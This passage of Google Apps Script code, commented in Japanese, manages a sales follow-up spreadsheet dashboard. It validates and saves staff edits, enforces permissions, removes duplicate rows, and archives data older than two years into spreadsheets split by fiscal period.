    });
  }));
}

/**
 * セルを「書式なしテキスト」にしたうえで文字列として書き込む。
 * 初期セットアップをやり直していない既存シートでも桁落ちしないよう、
 * 書き込みのたびに表示形式を整える。
 */
function setTextCell_(sheet, rowIndex, colIndex, value) {
  const cell = sheet.getRange(rowIndex, colIndex);
  cell.setNumberFormat('@');
  const s = (value === null || value === undefined) ? '' : String(value);
  if (s === '') {
    cell.clearContent();
  } else {
    cell.setValue(s);
  }
}

// 「リセール」列に入れてよい値（〇＝フォロー対応中／✖＝対象外／空欄＝未選択）
const RESALE_VALUES = ['〇', '✖', ''];

/**
 * 成約PAXを検証して正規化する（空欄、または0以上の整数のみ許可）。
 * この列は店舗別サマリのSUMIFSで合計されるため、文字列が混ざると集計から
 * 黙って除外され、PAX数が過少に見えてしまう。入口で弾いて防ぐ。
 * @return {number|string} 数値、または空欄を表す空文字
 */
function normalizeContractPax_(value) {
  if (value === undefined || value === null || String(value).trim() === '') return '';
  const s = String(value).trim();
  if (!/^[0-9]+$/.test(s)) {
    throw new Error('成約PAXは0以上の半角数字で入力してください（入力値: ' + value + '）');
  }
  const n = parseInt(s, 10);
  if (n > 999) {
    throw new Error('成約PAXの値が大きすぎます（入力値: ' + value + '）');
  }
  return n;
}

/**
 * データグリッドのテキストセル（成約PAX／ACT日／ACT内容／進捗メモ）の
 * ダブルクリック→インライン編集での即時同期保存に対応する汎用セル更新API。
 * 未成約理由・都市コード・詳細等、営業日報CSVから取り込む列はここでは更新できない
 * （EDITABLE_COLUMNS に無い列名を指定するとエラーになる）。
 * @param {string} sheetName 対象店舗シート名
 * @param {number} rowIndex シート上の物理行番号（整数）
 * @param {string} columnName HEADERS_MAIN に含まれる列名（EDITABLE_COLUMNSのいずれかのみ）
 * @param {*} value 更新後の値
 */
function updateCellValue(sheetName, rowIndex, columnName, value, expectedIdentity, expectedValue) {
  return lockedEndpoint_(function () { return updateCellValueImpl_(sheetName, rowIndex, columnName, value, expectedIdentity, expectedValue); });
}

/** updateCellValue の本体（同時実行制御は上の公開関数で行う。直接呼ばないこと） */
function updateCellValueImpl_(sheetName, rowIndex, columnName, value, expectedIdentity, expectedValue) {
  try {
    assertShopInScope_(sheetName);

    const rIdx = parseInt(rowIndex, 10);
    if (isNaN(rIdx) || rIdx < 2) {
      throw new Error('不正な行番号です: ' + rowIndex);
    }

    if (EDITABLE_COLUMNS.indexOf(columnName) === -1) {
      throw new Error('この列はスタッフによる編集ができません（CSV由来の読み取り専用列です）: ' + columnName);
    }
    if (columnName === 'リセール' && RESALE_VALUES.indexOf(String(value === undefined || value === null ? '' : value)) === -1) {
      throw new Error('リセール列には「〇」「✖」または空欄のみ設定できます: ' + value);
    }
    if (columnName === '成約PAX') {
      value = normalizeContractPax_(value);
    }

    const colIdx = HEADERS_MAIN.indexOf(columnName);
    if (colIdx === -1) {
      throw new Error('不正な列名です: ' + columnName);
    }

    const ss = SpreadsheetApp.getActiveSpreadsheet();
    const sheet = ss.getSheetByName(sheetName);
    if (!sheet) {
      throw new Error('シートが見つかりません: ' + sheetName);
    }
    assertRowIdentity_(sheet, rIdx, expectedIdentity);
    if (expectedValue !== undefined) {
      const exp = {}; exp[columnName] = expectedValue;
      assertNoConcurrentEdit_(sheet, sheetName, rIdx, exp, [columnName]);
    }

    if (TEXT_CELL_COLUMNS[columnName]) {
      setTextCell_(sheet, rIdx, colIdx + 1, value);
    } else {
      sheet.getRange(rIdx, colIdx + 1).setValue(safeCell_(value));
    }

    // アラート判定の基準日として、セル編集のたびに「最終アクション日」（21列目）を今日の日付で更新する
    // （最終アクション日そのものを手動編集した場合は、その値を尊重してここでは上書きしない）
    if (colIdx + 1 !== 21) {
      const todayStr = Utilities.formatDate(new Date(), Session.getScriptTimeZone(), 'yyyy-MM-dd');
      setTextCell_(sheet, rIdx, 21, todayStr);
    }

    const updatedValues = sheet.getRange(rIdx, 1, 1, HEADERS_MAIN.length).getValues()[0];
    const updatedObj = {};
    for (let c = 0; c < HEADERS_MAIN.length; c++) {
      updatedObj[HEADERS_MAIN[c]] = serializeCellValue_(updatedValues[c]);
    }
    updatedObj['対象年月日'] = normalizeTargetDate_(updatedValues[4]);
    updatedObj.__sheetName = sheetName;
    updatedObj.__rowIndex = rIdx;

    return { success: true, data: updatedObj };
  } catch (err) {
    if (err && err.conflict) return { success: false, error: err.message, conflict: true, currentRow: err.currentRow };
    return { success: false, error: errorForClient_(err) };
  }
}

/**
 * 編集できる7列（リセール・STS・成約PAX・ACT日・ACT内容・次回ACT・進捗★手入力・詳細）の
 * 変更をまとめて保存する。1件ずつ通信すると1行あたり数秒の待ちが発生し、続けて
 * 入力できないため、画面側で変更をためておき、この関数で一度に書き込む。
 *
 * changes の各要素は次の形。変更した項目だけを持たせる（持っていない項目は触らない）。
 *   { sheetName, rowIndex, 'リセール'?, 'STS'?, '成約PAX'?, 'ACT日'?, 'ACT内容'?,
 *     '次回ACT・進捗★手入力'?, '詳細'? }
 *
 * リセール・STS・成約PAXには、次の業務ルールを適用する。
 *   ・STSを「成約」にした行は成約PAXを保存し、リセールが空欄なら「✖」を補う
 *   ・STSを「成約」以外（失注／リセール中／未対応）にした行は成約PAXを消す
 *   ・成約PAXだけを変えられるのは、STSが「成約」の行のみ
 *   ・リセールを「✖」にした行はACT日が空欄なら保存日を自動で入れ、「－」に戻すとACT日も空欄に戻す
 * ACT日・ACT内容・次回ACT・進捗★手入力・詳細は、他の列との業務ルールを持たない単純な書き込み。
 *
 * @param {Array} changes 変更の配列
 * @return {Object} 成功件数・失敗した行の内訳・更新後の行データ
 */
function saveRowChanges(changes) {
  return lockedEndpoint_(function () { return saveRowChangesImpl_(changes); });
}

/** saveRowChanges の本体（同時実行制御は上の公開関数で行う。直接呼ばないこと） */
function saveRowChangesImpl_(changes) {
  try {
    if (!Array.isArray(changes) || changes.length === 0) {
      return { success: true, updatedCount: 0, updatedRows: [], failures: [] };
    }
    if (changes.length > 500) {
      throw new Error('一度に保存できるのは500件までです（指定: ' + changes.length + '件）。');
    }

    const ss = SpreadsheetApp.getActiveSpreadsheet();
    const COL_RESALE = HEADERS_MAIN.indexOf('リセール') + 1;
    const COL_STS = HEADERS_MAIN.indexOf('STS') + 1;
    const COL_PAX = HEADERS_MAIN.indexOf('成約PAX') + 1;
    const COL_ACT_DATE = HEADERS_MAIN.indexOf('ACT日') + 1;
    const COL_LAST_ACTION = HEADERS_MAIN.indexOf('最終アクション日') + 1;
    const todayStr = Utilities.formatDate(new Date(), Session.getScriptTimeZone(), 'yyyy-MM-dd');
    const VALID_STATUSES = ['', '失注', '成約', 'リセール中'];
    // ACT日・ACT内容・次回ACT・進捗★手入力・詳細は、他列との業務ルールを持たない
    // 単純な書き込みのみの列。まとめてループで処理する（ACT日は自動登録／自動クリアの
    // 対象でもあるため、明示的な指定があればそちらを優先させたい＝先に書き込む）。
    const SIMPLE_TEXT_COLUMNS = ['ACT日', 'ACT内容', '次回ACT・進捗★手入力', '詳細'];

    const updatedRows = [];
    const failures = [];

    // 権限確認は店舗マスタ・スタッフマスタを読み込むため、行ごとに行うと数百行の保存で
    // 数百回の読み込みになり非常に遅くなる。1回の保存の中では権限は変わらないので、最初に1回だけ読み込んで使い回す。
    const scopeShopList = getShopList_();
    const scopeCtx = getCurrentUserContext_();
    const twinCache = {}; // 同じ条件の相談が何番目かの確認で、店舗のシートを何度も読まないため

    changes.forEach(function (change) {
      const sheetName = change && change.sheetName;
      const rowIndex = change && change.rowIndex;
      try {
        assertShopInScope_(sheetName, scopeShopList, scopeCtx);

        const rIdx = parseInt(rowIndex, 10);
        if (isNaN(rIdx) || rIdx < 2) throw new Error('不正な行番号です: ' + rowIndex);

        const sheet = ss.getSheetByName(sheetName);
        if (!sheet) throw new Error('シートが見つかりません: ' + sheetName);
        assertRowIdentity_(sheet, rIdx, change.__identity, twinCache);

        const hasResale = Object.prototype.hasOwnProperty.call(change, 'リセール');
        const hasSts = Object.prototype.hasOwnProperty.call(change, 'STS');
        const hasPax = Object.prototype.hasOwnProperty.call(change, '成約PAX');
        const simpleColumnsPresent = SIMPLE_TEXT_COLUMNS.filter(function (c) {
          return Object.prototype.hasOwnProperty.call(change, c);
        });
        if (!hasResale && !hasSts && !hasPax && simpleColumnsPresent.length === 0) {
          throw new Error('変更内容がありません。');
        }

        // 他の人が先に変更していないかを確認する（変えた項目だけ。違えばこの行は何も書き込まない）
        const touched = [];
        if (hasResale) touched.push('リセール');
        if (hasSts) touched.push('STS');
        if (hasPax) touched.push('成約PAX');
        simpleColumnsPresent.forEach(function (cname) { touched.push(cname); });
        assertNoConcurrentEdit_(sheet, sheetName, rIdx, change.__expected, touched);

        // ---- 入力値の検証（1つでも不正ならこの行は何も書き込まない） ----
        let resaleValue = null;
        if (hasResale) {
          resaleValue = String(change['リセール'] === undefined || change['リセール'] === null ? '' : change['リセール']);
          if (RESALE_VALUES.indexOf(resaleValue) === -1) {
            throw new Error('リセール列には「〇」「✖」または空欄のみ設定できます: ' + change['リセール']);
          }
        }

        let stsValue = null;
        if (hasSts) {
          stsValue = String(change['STS'] === undefined || change['STS'] === null ? '' : change['STS']).trim();
          if (VALID_STATUSES.indexOf(stsValue) === -1) {
            throw new Error('不正なステータスです: ' + change['STS']);
          }
        }

        // 保存後のSTS（変更していなければ現在の値）
        const currentSts = String(sheet.getRange(rIdx, COL_STS).getValue() || '').trim();
        const nextSts = hasSts ? stsValue : currentSts;

        let paxValue = null;
        if (hasPax) {
          if (nextSts !== '成約') {
            throw new Error('成約PAXはSTSが「成約」の行のみ入力できます。');
          }
          paxValue = normalizeContractPax_(change['成約PAX']);
        }

        // ---- 書き込み ----
        if (hasResale) {
          setTextCell_(sheet, rIdx, COL_RESALE, resaleValue);
        }

        if (hasSts) {
          if (stsValue === '') {
            sheet.getRange(rIdx, COL_STS).clearContent();
          } else {
            sheet.getRange(rIdx, COL_STS).setValue(stsValue);
          }
        }

        if (nextSts === '成約') {
          // 成約PAXの指定があれば書き、無ければ既存の値を残す
          if (hasPax) sheet.getRange(rIdx, COL_PAX).setValue(paxValue);
          // ガードレール：成約になった際、リセールが空欄なら初期値を補う
          const resaleCell = sheet.getRange(rIdx, COL_RESALE);
          const resaleNow = resaleCell.getValue();
          if (resaleNow === '' || resaleNow === null) {
            setTextCell_(sheet, rIdx, COL_RESALE, '✖');
          }
        } else if (hasSts) {
          // 成約以外へ変えた行は成約PAXを消す（未対応に戻した場合も含む）
          sheet.getRange(rIdx, COL_PAX).clearContent();
        }

        // ACT日・ACT内容・メモ・詳細：単純な書き込み。このあとのリセール自動処理より
        // 先に反映しておくことで、同じ保存でACT日を明示的に指定した場合はそちらが
        // 優先される（自動登録・自動クリアが手入力の内容を上書きしない）。
        simpleColumnsPresent.forEach(function (colName) {
          const colIdx = HEADERS_MAIN.indexOf(colName) + 1;
          const v = change[colName];
          setTextCell_(sheet, rIdx, colIdx, v === undefined || v === null ? '' : v);
        });

        // リセールを「✖」（対象外）にした行は、以後アクションが発生しないため
        // ACT日が未入力ならこの保存日を自動で入れる（長期未対応アラートを止めるため）。
        // すでにACT日が入っている行は上書きしない。
        if (hasResale && resaleValue === '✖') {
          const actDateCell = sheet.getRange(rIdx, COL_ACT_DATE);
          const actDateNow = actDateCell.getValue();
          if (actDateNow === '' || actDateNow === null || actDateNow === undefined) {
            setTextCell_(sheet, rIdx, COL_ACT_DATE, todayStr);
          }
        } else if (hasResale && resaleValue === '') {
          // リセールを「－」（未対応）に選び直した＝入力を取り消したいということなので、
          // STSを「－」に戻すと成約PAXも消えるのと同様、ACT日も空欄に戻す。
          // （✖にした際の自動登録はもちろん、手入力したACT日もこの操作で一緒に取り消せる）
          setTextCell_(sheet, rIdx, COL_ACT_DATE, '');
        }

        setTextCell_(sheet, rIdx, COL_LAST_ACTION, todayStr);

        const values = sheet.getRange(rIdx, 1, 1, HEADERS_MAIN.length).getValues()[0];
        const obj = {};
        for (let c = 0; c < HEADERS_MAIN.length; c++) {
          obj[HEADERS_MAIN[c]] = serializeCellValue_(values[c]);
        }
        obj['対象年月日'] = normalizeTargetDate_(values[4]);
        obj.__sheetName = sheetName;
        obj.__rowIndex = rIdx;
        updatedRows.push(obj);
      } catch (rowErr) {
        // 1行の失敗で全体を止めない。どの行が失敗したかを画面へ返す。
        const failure = { sheetName: sheetName, rowIndex: rowIndex, error: rowErr.message };
        if (rowErr && rowErr.conflict) { failure.conflict = true; failure.currentRow = rowErr.currentRow; }
        failures.push(failure);
      }
    });

    return {
      success: true,
      updatedCount: updatedRows.length,
      updatedRows: updatedRows,
      failures: failures
    };
  } catch (err) {
    return { success: false, error: errorForClient_(err) };
  }
}

// ============================================================================
// 店舗マスタ管理（「店舗・スタッフ管理」タブ）
// ============================================================================

/**
 * マスタ管理権限が無い場合はエラーを投げる（店舗・スタッフ管理系API共通のガード）。
 */
function assertCanManageMaster_() {
  const ctx = getCurrentUserContext_();
  if (!ctx.canManageMaster) {
    throw new Error(permissionDeniedMessage_('店舗・スタッフマスタの管理', ctx));
  }
}

/**
 * 権限がない操作を断るときの文言。「なぜ断られたか」と「どうすれば使えるか」が分からないと、
 * 利用者は原因を探せないため、システムが認識している今のアカウントと状態を必ず添える。
 */
function permissionDeniedMessage_(what, ctx, allowedText) {
  const who = ctx.email ? 'ログイン中のアカウント「' + ctx.email + '」' : 'ログイン中のアカウント（メールアドレスを確認できません）';
  let reason;
  if (ctx.identified) {
    reason = 'スタッフマスタでの権限は「' + ctx.role + '」です。';
  } else {
    reason = 'スタッフマスタのGoogleアカウント欄に登録が見つからない（または無効化されている）ため、AL権限（全エリアの閲覧・入力のみ）と同じ扱いになっています。';
  }
  return what + 'は' + (allowedText ? allowedText + 'のみ' : '「マスタ管理」権限を持つ方のみ') + '実行できます。\n' + who + '：' + reason + '\n' +
    'マスタ管理者に登録を依頼してください。スプレッドシートを編集できる方は、メニュー' +
    '「未成約ダッシュボード」→「自分をマスタ管理者として登録」から登録できます。';
}

/**
 * 書き込み先の行数が足りない場合に行を追加する。
 * シートの既定は1000行で自動では増えないため、これを怠ると行が埋まった時点で
 * 「範囲の座標がシートのサイズから外れています」というエラーになる。
 * 追加のたびに呼ばれるのを避けるため、必要数より少し多めに確保する。
 * @param {Sheet} sheet 対象シート
 * @param {number} needed 必要な行数（最終行の行番号）
 */
function ensureRowCapacity_(sheet, needed) {
  const current = sheet.getMaxRows();
  if (current < needed) {
    sheet.insertRowsAfter(current, (needed - current) + 200);
  }
}

/**
 * 取り込み済みデータの重複行を削除する（マスタ管理者のみ）。
 * 「046」が数値46として保存されていた影響で重複判定がすり抜け、同じCSVを
 * 取り込むたびに行が増えてしまった分を後から掃除するための処理。
 *
 * ・重複判定はCSV取込と同じキー（対象年月日＋営業所コード＋社員番号＋都市コード＋出発年月）
 * ・同じキーの行が複数ある場合、スタッフが入力した内容（リセール／STS／成約PAX／
 *   ACT日／ACT内容／メモ）が入っている行を優先して残す。どれも空なら最初の1行を残す。
 * @param {boolean} dryRun trueなら件数を数えるだけで削除しない
 */
function removeDuplicateRows(dryRun) {
  return lockedEndpoint_(function () { return removeDuplicateRowsImpl_(dryRun); });
}

/** removeDuplicateRows の本体（同時実行制御は上の公開関数で行う。直接呼ばないこと） */
function removeDuplicateRowsImpl_(dryRun) {
  try {
    assertCanManageMaster_();
    const ss = SpreadsheetApp.getActiveSpreadsheet();
    const shops = getShopList_();
    const perSheet = {};
    let totalRemoved = 0;
    let totalKept = 0;

    // 消すのは「CSVの内容まで完全に同じ行」のうち、スタッフの入力が無い余分な行だけ。
    // 日付・店舗・担当者・都市・出発年月が同じでも、ほかの内容が違えば別のお客様なので残す。
    // 内容まで同じ別のお客様は、取込のときに控えた件数ぶんを残す。
    const hasStaffInput = function (row) {
      return STAFF_INPUT_COLUMN_INDEXES.some(function (i) {
        return String(serializeCellValue_(row[i])).trim() !== '';
      });
    };
    const twinCounts = readTwinCounts_(ss);

    shops.forEach(function (shop) {
      const sheet = ss.getSheetByName(shop.name);
      if (!sheet) return;
      const lastRow = sheet.getLastRow();
      if (lastRow < 3) return; // 見出し＋1行以下なら重複しようがない

      const values = sheet.getRange(2, 1, lastRow - 1, HEADERS_MAIN.length).getValues();

      const groups = {};
      values.forEach(function (row, idx) {
        const key = rowDedupKey_(row) + '｜' + csvAttributeText_(row, true);
        (groups[key] = groups[key] || []).push(idx);
      });

      const keepIdx = {};
      Object.keys(groups).forEach(function (key) {
        const idxs = groups[key];
        const edited = idxs.filter(function (i) { return hasStaffInput(values[i]); });
        const plain = idxs.filter(function (i) { return !hasStaffInput(values[i]); });
        const quota = Math.max(1, twinCounts[twinKey_(values[idxs[0]])] || 1);
        edited.concat(plain.slice(0, Math.max(0, quota - edited.length))).forEach(function (i) { keepIdx[i] = true; });
      });

      const kept = values.filter(function (row, idx) { return keepIdx[idx]; });
      const removed = values.length - kept.length;
      if (removed <= 0) return;

      perSheet[shop.name] = removed;
      totalRemoved += removed;
      totalKept += kept.length;

      if (!dryRun) {
        // 残す行を先頭から詰めて書き直し、余った行は内容を消す
        setValuesSafe_(sheet.getRange(2, 1, kept.length, HEADERS_MAIN.length), kept);
        const surplus = values.length - kept.length;
        if (surplus > 0) {
          sheet.getRange(2 + kept.length, 1, surplus, HEADERS_MAIN.length).clearContent();
        }
      }
    });

    // スタッフマスタ側の重複（社員番号の桁落ちで同じ人が二重登録された分）も掃除する
    const staffRemoved = removeDuplicateStaffRows_(ss, dryRun);

    return {
      success: true,
      dryRun: !!dryRun,
      removedCount: totalRemoved,
      keptCount: totalKept,
      perSheetCounts: perSheet,
      staffRemovedCount: staffRemoved
    };
  } catch (err) {
    return { success: false, error: err.message, detail: err.stack };
  }
}

/**
 * スタッフマスタの重複行（同一人物が二重登録されたもの）を削除する。
 * 社員番号の桁落ちで「01234」と「1234」が別人として登録されてしまった分を掃除する。
 * Googleアカウントや権限レベルが設定されている行を優先して残す。
 * @param {Spreadsheet} ss 対象のスプレッドシート
 * @param {boolean} dryRun trueなら件数を数えるだけ
 * @return {number} 削除した（または削除できる）行数
 */
function removeDuplicateStaffRows_(ss, dryRun) {
  const sheet = ss.getSheetByName(STAFF_MASTER_SHEET_NAME);
  if (!sheet) return 0;
  const lastRow = sheet.getLastRow();
  if (lastRow < 3) return 0;

  const values = sheet.getRange(2, 1, lastRow - 1, 6).getValues();
  // 設定が入っている行ほど残す価値が高い
  const weight = function (row) {
    let w = 0;
    if (String(row[3] || '').trim() !== '') w += 2;              // Googleアカウント
    if (normalizeRole_(row[4]) !== ROLE_GENERAL) w += 1;         // 一般以外の権限
    return w;
  };

  const bestByKey = {};
  values.forEach(function (row, idx) {
    const key = employeeKey_(row[1], row[2]);
    if (key === '_') return; // 空行は対象外
    const current = bestByKey[key];
    if (current === undefined || weight(row) > weight(values[current])) {
      bestByKey[key] = idx;
    }
  });

  const keepIdx = {};
  Object.keys(bestByKey).forEach(function (k) { keepIdx[bestByKey[k]] = true; });
  // 空行はそのまま残す（判定対象外のため）
  values.forEach(function (row, idx) {
    if (employeeKey_(row[1], row[2]) === '_') keepIdx[idx] = true;
  });

  const kept = values.filter(function (row, idx) { return keepIdx[idx]; });
  const removed = values.length - kept.length;
  if (removed <= 0 || dryRun) return removed;

  setValuesSafe_(sheet.getRange(2, 1, kept.length, 6), kept);
  sheet.getRange(2 + kept.length, 1, removed, 6).clearContent();
  return removed;
}

// ---- 古いデータのアーカイブ（多店舗展開時にダッシュボードが重くならないようにする） -------

// 期ごとのアーカイブ用スプレッドシートID一覧を保存しておくスクリプトプロパティのキー
// （{"46": {"id":"...", "url":"..."}, "47": {...}} というJSON文字列で保存する）
const ARCHIVE_SPREADSHEET_MAP_PROPERTY_KEY = 'ARCHIVE_SPREADSHEET_IDS_BY_PERIOD';
// 1回の実行にかける時間の上限（Apps Scriptの実行時間制限（6分）に対して余裕を持たせる）
const ARCHIVE_TIME_BUDGET_MS = 4.5 * 60 * 1000;
// CSV取り込みのついでにアーカイブを走らせるのは、取り込みまでに使った時間が短いときだけ
// （同じ1回の実行の中で合計6分の制限を超えないため）
const ARCHIVE_AFTER_IMPORT_MAX_START_MS = 2.5 * 60 * 1000;

// この実行（Webアプリの1回の呼び出し）が始まってからの経過時間を測る基準。
// Apps Scriptは呼び出しのたびにこのファイルを読み込み直すため、ここが実行の開始時刻になる。
const EXECUTION_STARTED_AT_MS = Date.now();
function executionElapsedMs_() {
  return Date.now() - EXECUTION_STARTED_AT_MS;
}

/**
 * 保存期間（直近2年）を過ぎたデータを、対象年月日が属する期（11月始まり・10月終わり）
 * ごとに分けて「未成約リスト履歴アーカイブ_◯◯期」という別のスプレッドシートへ退避し、
 * 各店舗のデータシートからは削除する（マスタ管理者のみ）。
 *
 * ダッシュボードは常に各店舗シートを先頭行から最終行まで丸ごと読んでから絞り込みを
 * かけているため、これをしないと店舗数・運用年数が増えるほど読み込みが際限なく
 * 重くなってしまう。削除の基準は getRetentionCutoffDate_()（＝ダッシュボードに
 * 表示されなくなる基準）と同じなので、実行してもダッシュボードの見え方は変わらない。
 *
 * ・アーカイブを1つのファイルにまとめず期ごとに分けているのは、このファイル自体が
 *   将来（60店舗規模で何年も運用した場合に）Googleスプレッドシート1ファイルあたりの
 *   セル数上限（1000万セル）に達してしまうのを防ぐため。期ごとに新しいファイルへ
 *   切り替わるので、1ファイルが際限なく大きくなることがない。
 * ・退避したデータは消えるわけではなく、アーカイブ側のスプレッドシートにそのまま残る。
 * ・処理に時間がかかりすぎる場合は途中で安全に打ち切り、残りの店舗は次回の実行
 *   （このボタンの再実行、または次回のCSVインポート時）に自動的に続きから処理される。
 *   何度実行しても同じ基準でスキャンし直すだけなので、重ねて実行しても安全（冪等）。
 */
function archiveOldData() {
  return lockedEndpoint_(function () { return archiveOldDataImpl_(); });
}

/** archiveOldData の本体（同時実行制御は上の公開関数で行う。直接呼ばないこと） */
function archiveOldDataImpl_() {
  try {
    assertCanManageMaster_();
    const ss = SpreadsheetApp.getActiveSpreadsheet();
    return archiveOldData_(ss);
  } catch (err) {
    return { success: false, error: errorForClient_(err) };
  }
}

/**
 * 実行前に「今アーカイブを実行すると何件動くか」を期ごとの内訳つきで確認するための
 * 軽量プレビュー。対象年月日の列だけを読むため、実データ全体を読むより軽い。
 */
function getArchivePreview() {
  try {
    assertCanManageMaster_();
    const ss = SpreadsheetApp.getActiveSpreadsheet();
    const cutoff = getRetentionCutoffDate_();
    const shops = getShopList_();
    let eligibleCount = 0;
    const countsByPeriod = {};
    shops.forEach(function (shop) {
      const sheet = ss.getSheetByName(shop.name);
      if (!sheet) return;
      const lastRow = sheet.getLastRow();
      if (lastRow < 2) return;
      const dates = sheet.getRange(2, 5, lastRow - 1, 1).getValues(); // 対象年月日（5列目）だけ
      dates.forEach(function (r) {
        const d = normalizeTargetDate_(r[0]);
        if (d && d < cutoff) {
          eligibleCount++;
          addToPeriodCount_(countsByPeriod, d);
        }
      });
    });
    return {
      success: true,
      cutoffDate: cutoff,
      eligibleCount: eligibleCount,
      periods: buildPeriodBreakdown_(countsByPeriod)
    };
  } catch (err) {
    return { success: false, error: errorForClient_(err) };
  }
}

// 対象年月日から期を特定できない行（想定外の日付形式など）をまとめておくための特別キー。
// 空扱いで永遠に退避されず取り残されることが無いよう、この行も必ずどこかのアーカイブへ入れる。
const ARCHIVE_UNKNOWN_PERIOD_KEY = 'unknown';

/** 対象年月日が属する期をキーにして件数を積み上げる（期を特定できない値は「期不明」に計上する） */
function addToPeriodCount_(countsByPeriod, targetDate) {
  const info = getFiscalPeriodInfo_(targetDate);
  const key = info ? String(info.periodNumber) : ARCHIVE_UNKNOWN_PERIOD_KEY;
  countsByPeriod[key] = (countsByPeriod[key] || 0) + 1;
}

/** 期ごとの件数マップを、画面表示用に「古い期→新しい期→期不明」の順の配列へ整形する */
function buildPeriodBreakdown_(countsByPeriod) {
  const archiveMap = getArchiveSpreadsheetMap_();
  const result = Object.keys(countsByPeriod)
    .filter(function (k) { return k !== ARCHIVE_UNKNOWN_PERIOD_KEY; })
    .map(Number)
    .sort(function (a, b) { return a - b; })
    .map(function (periodNumber) {
      const entry = archiveMap[String(periodNumber)];
      return {
        periodNumber: periodNumber,
        label: fiscalYearLabel_(periodNumber),
        count: countsByPeriod[String(periodNumber)],
        archiveUrl: entry ? entry.url : ''
      };
    });
  if (countsByPeriod[ARCHIVE_UNKNOWN_PERIOD_KEY]) {
    const entry = archiveMap[ARCHIVE_UNKNOWN_PERIOD_KEY];
    result.push({
      periodNumber: null,
      label: '期を判定できなかったデータ',
      count: countsByPeriod[ARCHIVE_UNKNOWN_PERIOD_KEY],
      archiveUrl: entry ? entry.url : ''
    });
  }
  return result;
}

/** 実際の退避処理。CSV取り込み完了時の自動実行と、手動ボタンの両方から呼ばれる。 */
function archiveOldData_(ss) {
  const cutoff = getRetentionCutoffDate_();
  const shops = getShopList_();
  const perShopCounts = {};
  const countsByPeriod = {};
  let totalArchived = 0;
  const processedShops = [];
  const remainingShops = [];
  // このアーカイブ実行1回の間だけ有効なキャッシュ。店舗×期の組み合わせごとに
  // スクリプトプロパティの再読込・スプレッドシートの再オープンをしないようにするため。
  const archiveRunCache = { map: null, spreadsheets: {} };

  for (let i = 0; i < shops.length; i++) {
    // 取り込みなど、アーカイブより前に使った時間も含めた「この実行の経過時間」で打ち切る
    if (executionElapsedMs_() > ARCHIVE_TIME_BUDGET_MS) {
      remainingShops.push(shops[i].name);
      continue;
    }
    const shop = shops[i];
    const sheet = ss.getSheetByName(shop.name);
    if (!sheet) continue;
    const lastRow = sheet.getLastRow();
    if (lastRow < 2) { processedShops.push(shop.name); continue; }

    const values = sheet.getRange(2, 1, lastRow - 1, HEADERS_MAIN.length).getValues();
    const toKeep = [];
    const toArchiveByPeriod = {}; // 期番号(文字列)または"unknown" -> 行の配列
    const oldIdxs = []; // 退避する行の位置（values内の0始まり。シート上は +2 行目）
    values.forEach(function (row, idx) {
      const targetDate = normalizeTargetDate_(row[4]); // 対象年月日（5列目）
      if (!(targetDate && targetDate < cutoff)) {
        toKeep.push(row);
        return;
      }
      oldIdxs.push(idx);
      // 保存期間を過ぎている以上、対象年月日から期が判定できない場合でも「期不明」として
      // 必ずどこかへ退避する（判定できないからといって元のシートに残すと、原因が直らない限り
      // 毎回スキャン対象になり続け、永久に軽くならないため）。
      const info = getFiscalPeriodInfo_(targetDate);
      const key = info ? String(info.periodNumber) : ARCHIVE_UNKNOWN_PERIOD_KEY;
      if (!toArchiveByPeriod[key]) toArchiveByPeriod[key] = [];
      toArchiveByPeriod[key].push(row);
    });

    const periodKeys = Object.keys(toArchiveByPeriod);
    if (periodKeys.length === 0) {
      processedShops.push(shop.name);
      continue;
    }

    periodKeys.forEach(function (periodKey) {
      const rowsForPeriod = toArchiveByPeriod[periodKey];
      const archiveSs = getOrCreateArchiveSpreadsheetForPeriod_(periodKey, archiveRunCache);
      const archiveSheet = ensureArchiveShopSheet_(archiveSs, shop.name);
      // 前回の実行が「退避先へ書いた後、元のシートを書き直す前」に止まっていた場合、同じ行が
      // 退避先に既にある。二重に書かないよう、退避先にある同一の行は書き込みから除く
      // （元のシートからはどのみち取り除く）。
      const rowsToWrite = excludeAlreadyArchivedRows_(archiveSheet, rowsForPeriod);
      if (rowsToWrite.length > 0) {
        const archiveStartRow = archiveSheet.getLastRow() + 1;
        ensureRowCapacity_(archiveSheet, archiveStartRow + rowsToWrite.length - 1);
        setValuesSafe_(archiveSheet.getRange(archiveStartRow, 1, rowsToWrite.length, HEADERS_MAIN.length), rowsToWrite);
      }

      countsByPeriod[periodKey] = (countsByPeriod[periodKey] || 0) + rowsForPeriod.length;
      totalArchived += rowsForPeriod.length;
    });

    removeArchivedRowsFromSheet_(sheet, values, toKeep, oldIdxs);

    perShopCounts[shop.name] = values.length - toKeep.length;
    processedShops.push(shop.name);
  }

  return {
    success: true,
    cutoffDate: cutoff,
    archivedCount: totalArchived,
    perShopCounts: perShopCounts,
    periods: buildPeriodBreakdown_(countsByPeriod),
    processedShopCount: processedShops.length,
    remainingShopCount: remainingShops.length,
    remainingShops: remainingShops
  };
}

/**
 * 退避し終えた行を元の店舗シートから取り除く。
 * 連続した退避行のかたまりごとに、下から順に行を削除する。1回の削除は途中で終わらないため、
 * 処理が途中で止まっても「行が重複して残る」ことはなく、次回の実行で残りを続きから退避できる
 * （退避先には同じ行を二重に書かない）。
 * 古い行が飛び飛びに大量にある特殊な並びのときだけは、削除回数が多すぎて時間切れになるのを避けるため、
 * 残す行を詰めて書き直す方法を使う（この場合、途中で止まると末尾に同じ行が残ることがあり、
 * 「重複を削除」で整理できる）。
 */
const ARCHIVE_MAX_DELETE_RUNS = 40;
function removeArchivedRowsFromSheet_(sheet, values, toKeep, oldIdxs) {
  if (oldIdxs.length === 0) return;
  // 連続区間（開始位置, 件数）にまとめる
  const runs = [];
  oldIdxs.forEach(function (idx) {
    const last = runs[runs.length - 1];
    if (last && last.start + last.count === idx) last.count++;
    else runs.push({ start: idx, count: 1 });
  });

  if (runs.length > ARCHIVE_MAX_DELETE_RUNS) {
    if (toKeep.length > 0) {
      setValuesSafe_(sheet.getRange(2, 1, toKeep.length, HEADERS_MAIN.length), toKeep);
    }
    const surplus = values.length - toKeep.length;
    if (surplus > 0) {
      sheet.getRange(2 + toKeep.length, 1, surplus, HEADERS_MAIN.length).clearContent();
    }
    return;
  }

  // シートの見出し行（固定行）以外の行を全部は削除できないため、行数の余裕を確保しておく
  if (sheet.getMaxRows() < values.length + 3) {
    sheet.insertRowsAfter(sheet.getMaxRows(), values.length + 3 - sheet.getMaxRows());
  }
  for (let i = runs.length - 1; i >= 0; i--) {
    sheet.deleteRows(runs[i].start + 2, runs[i].count);
  }
}

